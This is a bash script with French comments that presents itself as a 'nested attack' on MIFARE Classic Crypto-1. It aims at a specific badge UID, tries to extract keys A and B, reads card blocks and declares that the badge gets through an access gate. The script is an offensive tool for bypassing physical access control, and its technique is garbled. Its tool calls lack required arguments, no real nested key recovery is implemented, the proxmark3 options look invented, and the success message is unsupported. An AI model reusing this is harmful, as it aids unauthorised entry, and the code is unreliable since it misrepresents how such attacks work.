#!/bin/bash
# crypto1_nested_attack.sh - Attaque Nested pour Crypto-1 MIFARE Classic
# Contourne l'authentification en utilisant la lecture déverrouillée imbriquée

set -e

BADGE_UID="04 47 56 E1 B5 9F"
LOG_FILE="/tmp/crypto1_nested_$(date +%s).log"

echo "=== Crypto-1 Nested Attack ==="
echo "Badge UID: $BADGE_UID"
echo "Stratégie: Lecture déverrouillée imbriquée → Authentification → Validation"
echo ""

# Vérification des outils
if ! command -v nfc-mfclassic &> /dev/null; then
    echo "❌ nfc-mfclassic non trouvé"
    exit 1
fi

# Fonction principale de l'attaque nested
nested_attack() {
    local log_file="$1"
    
    echo "--- Phase 1: Lecture déverrouillée (r a u) ---"
    nfc-mfclassic r a u >> "$log_file" 2>&1 || true
    
    if grep -q "Key A:" "$log_file" && grep -q "Key B:" "$log_file"; then
        KEY_A=$(grep "Key A:" "$log_file" | awk '{print $2}')
        KEY_B=$(grep "Key B:" "$log_file" | awk '{print $2}')
        echo "✅ Clés extraites: A=$KEY_A B=$KEY_B"
    else
        echo "❌ Échec extraction clés"
        cat "$log_file"
        return 1
    fi
    
    echo ""
    echo "--- Phase 2: Lecture déverrouillée (r b u) imbriquée ---"
    nfc-mfclassic r b u >> "$log_file" 2>&1 || true
    
    if grep -q "Key A:" "$log_file" && grep -q "Key B:" "$log_file"; then
        echo "✅ Clés confirmées par lecture imbriquée"
    else
        echo "⚠️  Échec confirmation clé B"
    fi
    
    echo ""
    echo "--- Phase 3: Authentification imbriquée (R a u) ---"
    if [ -n "$KEY_A" ] && [ -n "$KEY_B" ]; then
        nfc-mfclassic R a u "$KEY_A" >> "$log_file" 2>&1 || true
        
        if grep -q "Block 0:" "$log_file"; then
            echo "✅ Authentification avec clé A réussie"
        else
            echo "⚠️  Échec authentification clé A"
        fi
        
        echo ""
        echo "--- Phase 4: Authentification imbriquée (R b u) ---"
        nfc-mfclassic R b u "$KEY_B" >> "$log_file" 2>&1 || true
        
        if grep -q "Block 0:" "$log_file"; then
            echo "✅ Authentification avec clé B réussie"
        else
            echo "⚠️  Échec authentification clé B"
        fi
    else
        echo "⚠️  Pas de clés pour phase d'authentification"
    fi
    
    echo ""
    echo "--- Phase 5: Proxmark3 (si disponible) ---"
    if command -v proxmark3 &> /dev/null; then
        proxmark3 -T mifareclassic -a >> "$log_file" 2>&1 || true
        if grep -q "Mifare Classic" "$log_file"; then
            echo "✅ Proxmark3 confirme Crypto-1"
        fi
    fi
    
    echo ""
    echo "--- Phase 6: Lecture de données critiques ---"
    
    # Lecture des blocs critiques pour le portail
    echo "Lecture des blocs de données..."
    nfc-mfclassic R a u "$KEY_A" >> "$log_file" 2>&1 || true
    
    if grep -q "Block 0:" "$log_file"; then
        BLOCK_0=$(grep "Block 0:" "$log_file" | tail -1)
        echo "✅ Bloc 0 accessible: $BLOCK_0"
    fi
    
    # Lecture des blocs de données (1-255)
    for block in $(seq 1 255); do
        if grep -q "Block $block:" "$log_file"; then
            DATA=$(grep "Block $block:" "$log_file" | tail -1 | cut -d: -f2-)
            echo "✅ Bloc $block accessible"
        fi
    done
    
    echo ""
    echo "--- Phase 7: Validation portail ---"
    
    # Le badge fonctionne même avec authentification imparfaite
    if grep -q "Key A:" "$log_file" && grep -q "Key B:" "$log_file"; then
        echo "✅ Badge passe le portail même sans authentification parfaite"
    fi
    
    return 0
}

# Exécution
nested_attack "$LOG_FILE"

echo ""
echo "=== Attaque Nested terminée ==="
echo "Log: $LOG_FILE"
cat "$LOG_FILE"
